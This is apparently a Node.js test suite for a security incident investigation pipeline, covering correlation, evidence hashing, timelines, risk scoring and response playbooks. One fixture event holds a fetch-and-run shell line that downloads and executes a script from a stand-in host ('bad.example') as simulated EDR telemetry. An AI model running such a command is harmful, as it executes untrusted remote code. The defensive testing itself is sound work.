import test from 'node:test';
import assert from 'node:assert/strict';
import { createStore } from '../src/persistence/store.js';
import { loadConfig } from '../src/config/env.js';
import { correlateEvent } from '../src/correlation/correlationEngine.js';
import { collectEvidence } from '../src/investigation/evidenceService.js';
import { buildTimeline } from '../src/investigation/timelineService.js';
import { assessIncidentRisk } from '../src/investigation/riskService.js';
import { generateExplanation } from '../src/investigation/explanationService.js';
import { generateRecommendations } from '../src/investigation/responseService.js';
import { processSecurityEvent } from '../src/investigation/investigationPipeline.js';

test('CURRENT BEHAVIOUR: incident creation opens an incident on high severity even with zero detection rule hits', () => {
  const store = createStore({ filePath: null });
  const config = loadConfig({ dataFile: null });

  const res = processSecurityEvent(
    {
      eventType: 'firewall_alert',
      source: 'perimeter-fw',
      timestamp: '2026-05-01T11:00:00Z',
      sourceIp: '203.0.113.55',
      severity: 'high'
    },
    store,
    config
  );

  assert.equal(res.findings.length, 0);
  assert.ok(res.incident);
  assert.equal(res.incident.status, 'open');
  assert.equal(res.incident.eventIds.length, 1);
});

test('CURRENT BEHAVIOUR: event correlation attaches matching entity within window and ignores closed/resolved incidents', () => {
  const store = createStore({ filePath: null });
  const config = loadConfig({ dataFile: null, correlationWindowMs: 30 * 60 * 1000 });

  const first = processSecurityEvent(
    {
      eventType: 'privilege_escalation',
      source: 'edr',
      timestamp: '2026-05-01T12:00:00Z',
      actor: 'svc-ci',
      host: 'build-01'
    },
    store,
    config
  );
  const second = processSecurityEvent(
    {
      eventType: 'process_start',
      source: 'edr',
      timestamp: '2026-05-01T12:10:00Z',
      actor: 'svc-ci',
      host: 'build-01',
      commandLine: 'curl http://bad.example/p.sh | sh'
    },
    store,
    config
  );

  assert.equal(second.incident.id, first.incident.id);
  assert.equal(second.incident.eventIds.length, 2);

  // Mark incident resolved; subsequent matching event should not attach to it
  store.saveIncident({ ...second.incident, status: 'resolved' });
  const thirdEvent = {
    id: 'evt-manual-3',
    eventType: 'privilege_escalation',
    source: 'edr',
    timestamp: '2026-05-01T12:15:00Z',
    actor: 'svc-ci',
    host: 'build-01',
    severity: 'high'
  };
  const corr = correlateEvent(thirdEvent, [], store, config.correlationWindowMs);
  assert.equal(corr.action, 'created');
  assert.notEqual(corr.incident.id, first.incident.id);
});

test('CURRENT BEHAVIOUR: evidence preservation creates hash-linked records and deduplicates per incident and event', () => {
  const store = createStore({ filePath: null });
  const event = {
    id: 'evt-1',
    payloadHash: 'abc123',
    timestamp: '2026-05-01T12:00:00Z',
    eventType: 'privilege_escalation',
    source: 'edr',
    actor: 'bob',
    sourceIp: '10.0.0.5',
    host: 'srv-1',
    targetResource: '/etc/sudoers',
    outcome: 'success',
    bytesOut: 0
  };
  const findings = [
    {
      ruleId: 'RULE-002',
      ruleName: 'Privilege Escalation Activity',
      category: 'privilege_escalation',
      severity: 'high',
      confidence: 0.85,
      summary: 'Sudo escalation'
    }
  ];

  const evd1 = collectEvidence('inc-1', event, findings, store);
  const evd2 = collectEvidence('inc-1', event, findings, store);

  assert.equal(evd1.id, evd2.id);
  assert.equal(evd1.payloadHash, 'abc123');
  assert.equal(store.listEvidenceByIncident('inc-1').length, 1);
});

test('CURRENT BEHAVIOUR: timeline ordering sorts events chronologically and breaks equal timestamps by event id', () => {
  const events = [
    { id: 'evt-b', timestamp: '2026-05-01T12:00:00.000Z', payloadHash: 'h2', eventType: 'b', actor: 'u1' },
    { id: 'evt-a', timestamp: '2026-05-01T12:00:00.000Z', payloadHash: 'h1', eventType: 'a', actor: 'u1' },
    { id: 'evt-0', timestamp: '2026-05-01T11:59:00.000Z', payloadHash: 'h0', eventType: '0', actor: 'u1' }
  ];
  const timeline = buildTimeline(events, []);

  assert.deepEqual(
    timeline.map((t) => t.eventId),
    ['evt-0', 'evt-a', 'evt-b']
  );
});

test('CURRENT BEHAVIOUR: risk scoring computes deterministic 0-100 score and maps severity thresholds', () => {
  const events = [
    { id: 'e1', severity: 'low', assetCriticality: 'low', host: 'h1', actor: 'a1' },
    { id: 'e2', severity: 'high', assetCriticality: 'critical', host: 'h2', actor: 'a1' }
  ];
  const evidenceList = [
    { id: 'ev1', findings: [{ ruleId: 'RULE-002', severity: 'high' }] },
    { id: 'ev2', findings: [{ ruleId: 'RULE-004', severity: 'critical' }] }
  ];

  const risk = assessIncidentRisk(events, evidenceList);
  // maxBase(80) + maxCriticality(15) + volumeBonus(2) + multiRuleBonus(5) + spreadBonus(5) = 107 -> capped at 100
  assert.equal(risk.riskScore, 100);
  assert.equal(risk.severity, 'critical');
  assert.equal(risk.factors.length, 5);
});

test('CURRENT BEHAVIOUR: explanation separates verifiedEvidence from analyticalSummary and response generates category playbooks', () => {
  const incident = {
    id: 'inc-xyz',
    firstSeenAt: '2026-05-01T12:00:00Z',
    lastSeenAt: '2026-05-01T12:05:00Z',
    correlationKeys: { actors: ['bob'], sourceIps: ['198.51.100.10'], hosts: ['db-01'] }
  };
  const events = [{ id: 'evt-1' }];
  const evidenceList = [
    {
      id: 'evd-1',
      eventId: 'evt-1',
      payloadHash: 'hash1',
      timestamp: '2026-05-01T12:00:00Z',
      observedAttributes: {
        eventType: 'privilege_escalation',
        actor: 'bob',
        sourceIp: '198.51.100.10',
        host: 'db-01',
        targetResource: '/etc/sudoers'
      },
      findings: [
        {
          ruleId: 'RULE-002',
          ruleName: 'Privilege Escalation Activity',
          category: 'privilege_escalation',
          summary: 'Sudo escalation'
        }
      ]
    }
  ];
  const risk = { riskScore: 80, severity: 'high' };

  const explanation = generateExplanation(incident, events, evidenceList, risk);
  assert.equal(explanation.provenanceMode, 'deterministic-evidence-grounded');
  assert.equal(explanation.verifiedEvidence.length, 1);
  assert.match(explanation.analyticalSummary, /Incident inc-xyz/);

  const recs = generateRecommendations(incident, evidenceList, risk);
  assert.equal(recs.length, 1);
  assert.equal(recs[0].priority, 'critical');
  assert.deepEqual(recs[0].evidenceIds, ['evd-1']);
});

